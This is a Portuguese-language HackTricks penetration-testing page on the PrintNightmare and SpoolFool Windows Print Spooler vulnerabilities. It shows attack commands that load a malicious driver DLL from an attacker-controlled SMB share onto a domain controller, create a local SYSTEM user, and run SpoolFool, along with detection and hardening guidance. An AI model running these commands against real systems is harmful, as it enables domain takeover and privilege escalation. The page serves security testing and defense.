# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE no spooler de impressão do Windows)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare é o nome coletivo dado a uma família de vulnerabilidades no serviço **Spooler de Impressão** do Windows que permitem a **execução arbitrária de código como SYSTEM** e, quando o spooler está acessível por RPC, **execução remota de código (RCE) em controladores de domínio e servidores de arquivos**. As CVEs mais amplamente exploradas são **CVE-2021-1675** (inicialmente classificada como LPE) e **CVE-2021-34527** (RCE completa). Problemas posteriores, como **CVE-2021-34481 (“Point & Print”)** e **CVE-2022-21999 (“SpoolFool”)** , comprovam que a superfície de ataque ainda está longe de estar fechada.

Se você está procurando por **coerção de autenticação / relay** pelo spooler, em vez de **RCE/LPE baseada em driver**, consulte [esta outra página sobre abuso de coerção de impressora](printers-spooler-service-abuse.md). Esta página se concentra em **carregar drivers / DLLs como SYSTEM**.

Para o estouro de heap separado da **enumeração de formulários** e seu limite de alcançabilidade em processo, que exige administrador e `SeDebugPrivilege`, consulte consulte [os comprimentos de saída declarados pelo chamador e as strings empacotadas de trás para frente](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Componentes vulneráveis e CVEs

| Ano | CVE | Nome abreviado | Primitiva | Observações |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“PrintNightmare nº 1”|LPE|Corrigida na atualização cumulativa de junho de 2021, mas contornada pela CVE-2021-34527|
|2021|CVE-2021-34527|“Pesadelo da impressão”|RCE/LPE|`AddPrinterDriverEx` permite que usuários autenticados carreguem uma DLL de driver de um compartilhamento remoto; após agosto de 2021, isso geralmente exige políticas de Point & Print enfraquecidas|
|2021|CVE-2021-34481|“Apontar e imprimir”|LPE|Instalação de drivers não assinados por usuários sem privilégios de administrador|
|2022|CVE-2022-21999|“SpoolFool”|LPE|Criação arbitrária de diretórios → instalação de DLL – funciona após os patches de 2021|

Todos abusam de um dos **métodos RPC MS-RPRN / MS-PAR** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) ou das relações de confiança no **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Técnicas de exploração

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Comprometimento remoto de controlador de domínio (CVE-2021-34527)

Um usuário de domínio autenticado, mas **sem privilégios** , pode executar DLLs arbitrárias como **NT AUTHORITY\SYSTEM** em um spooler remoto (geralmente o controlador de domínio) por meio de:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

PoCs populares incluem **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) e os módulos `misc::printnightmare / lsa::addsid` de Benjamin Delpy no **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Escalada local de privilégios (qualquer versão compatível do Windows, 2021–2024)

A mesma API pode ser chamada **localmente** para carregar um driver de `C:\Windows\System32\spool\drivers\x64\3\` e obter privilégios de SYSTEM:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Triagem moderna em hosts com patches

Em um host totalmente atualizado, as PoCs públicas do PrintNightmare costumam falhar porque agora o Windows usa por padrão a instalação de drivers de impressora **somente por administradores** (`RestrictDriverInstallationToAdministrators=1` desde 10 de agosto de 2021). Antes de testar um exploit em um alvo, verifique primeiro se o ambiente reverteu essa alteração de segurança para implantações de impressoras legadas:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Os dois valores fracos mais interessantes costumam ser:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

No Linux, confirme rapidamente que o alvo expõe as interfaces RPC de impressão relevantes antes de executar uma PoC:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Algumas ferramentas públicas mais recentes também oferecem um fluxo de trabalho mais seguro de **verificação/listagem** antes de enviar uma DLL:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Se você receber `RPC_E_ACCESS_DENIED` (`0x8001011b`) como usuário com poucos privilégios, geralmente está vendo o comportamento padrão posterior a 2021, e não uma falha de transporte.

> No Windows 11 22H2+ e em versões mais recentes de cliente, a impressão remota usa por padrão **RPC sobre TCP** , e **RPC sobre pipes nomeados** (`\PIPE\spoolss`) fica desativado, a menos que seja reativado explicitamente. Algumas PoCs antigas e anotações de laboratório ainda presumem que o pipe nomeado está acessível.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Abuso do Package Point & Print em redes “com patches”

Muitos ambientes empresariais permaneceram **vulneráveis devido a políticas** após os patches originais de 2021, porque os fluxos de trabalho do suporte técnico ou dos servidores de impressão ainda exigiam que usuários sem privilégios de administrador instalassem/atualizassem drivers. Na prática, o manual de ataque passa a ser:

- Se os avisos de segurança estiverem totalmente desativados, o **PrintNightmare clássico com DLL arbitrária** continua sendo o caminho mais curto.
- Se `Only use Package Point and Print` estiver ativado, geralmente é preciso migrar para um caminho com **driver assinado compatível com pacotes** , em vez de simplesmente soltar uma DLL.<sup>[[3]](#references)</sup>
- Pesquisas de 2024 mostraram que **`Package Point and Print - Approved servers` não é, por si só, um limite de confiança rígido**: se um atacante puder falsificar ou sequestrar a resolução de nomes de um servidor de impressão aprovado, as vítimas ainda poderão ser redirecionadas para um servidor malicioso que satisfaça as verificações de política.<sup>[[4]](#references)</sup>
- Até combinar o endurecimento de UNC com RPC sobre SMB forçado pode ser pouco confiável, pois clientes modernos podem **recorrer a RPC sobre TCP**.<sup>[[4]](#references)</sup>

É por isso que a exploração moderna no estilo PrintNightmare costuma envolver mais **abusar das políticas de implantação de impressoras empresariais** do que repetir sem alterações o PoC original de 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – contornando as correções de 2021

As correções da Microsoft de 2021 bloquearam o carregamento remoto de drivers, mas **não reforçaram as permissões dos diretórios**. O SpoolFool explora o parâmetro `SpoolDirectory` para criar um diretório arbitrário em `C:\Windows\System32\spool\drivers\`, grava uma DLL com payload e força o spooler a carregá-la:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> O exploit funciona em sistemas Windows 7 → Windows 11 e Server 2012R2 → 2022 totalmente corrigidos, antes das atualizações de fevereiro de 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Detecção e busca de ameaças

* **Logs do PrintService** – habilite o canal *Microsoft-Windows-PrintService/Operational* e monitore o **Event ID 316** (driver adicionado/atualizado; geralmente inclui os nomes das DLLs) em tentativas bem-sucedidas e malsucedidas. Combine-o com o **Event ID 808/811** para identificar falhas suspeitas no carregamento de módulos/drivers do spooler.
* **Sysmon** – `Event ID 7` (imagem carregada) ou `11/23` (gravação/exclusão de arquivo) dentro de `C:\Windows\System32\spool\drivers\*` quando o processo pai é **spoolsv.exe**.
* **Linhagem de processos** – gere um alerta sempre que **spoolsv.exe** iniciar `cmd.exe`, `rundll32.exe`, PowerShell ou qualquer processo filho não assinado e inesperado.
* **Telemetria de rede** – buscas SMB inesperadas de `spoolsv.exe` em compartilhamentos controlados por invasores ou tráfego RPC de impressora incomum vindo de servidores que não deveriam funcionar como servidores de impressão são ambos fortes indícios.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Mitigação e reforço da segurança

1. **Instale as correções!** – aplique a atualização cumulativa mais recente em todos os hosts Windows que tenham o serviço Print Spooler instalado.
2. **Desabilite o spooler onde ele não for necessário**, especialmente nos controladores de domínio:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Bloqueie conexões remotas** e permita a impressão local – Política de Grupo: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Mantenha o Point & Print restrito a administradores** definindo:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Orientações detalhadas na Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Se os requisitos do negócio exigirem `RestrictDriverInstallationToAdministrators=0`, considere qualquer outra política de impressora apenas uma **mitigação parcial**. No mínimo, prefira **drivers compatíveis com pacotes**, habilite **Usar somente Point and Print de pacotes** e restrinja **Point and Print de pacotes – servidores aprovados** a servidores de impressão explícitos na floresta.<sup>[[3]](#references)</sup>
6. **Não reverta a privacidade do RPC de impressora** apenas para corrigir mapeamentos de impressora com problemas. Ambientes que definem `RpcAuthnLevelPrivacyEnabled=0` estão desfazendo o reforço de segurança introduzido para **CVE-2021-1678** e geralmente merecem análise adicional durante um trabalho de segurança.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Pesquisas e ferramentas relacionadas

* Módulos [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – implementação padrão do Impacket com os modos `-check`, `-list` e `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – wrapper com entrega SMB integrada, suporte a vários alvos e modos `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – exploração de drivers de impressora vulneráveis próprios por meio do Point & Print de pacotes
* Exploração e análise do SpoolFool
* Micropatches do 0patch para o SpoolFool e outros bugs do spooler

Se quiser **forçar a autenticação** através do spooler em vez de carregar um driver, vá para [abuso do serviço de spooler de impressão](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Microsoft – KB5005652: Gerenciar o novo comportamento padrão de instalação de drivers do Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Guia prático do PrintNightmare em 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – O PrintNightmare ainda não acabou](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - Explorando o Reversing ER 11 (PDF completo da pesquisa)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
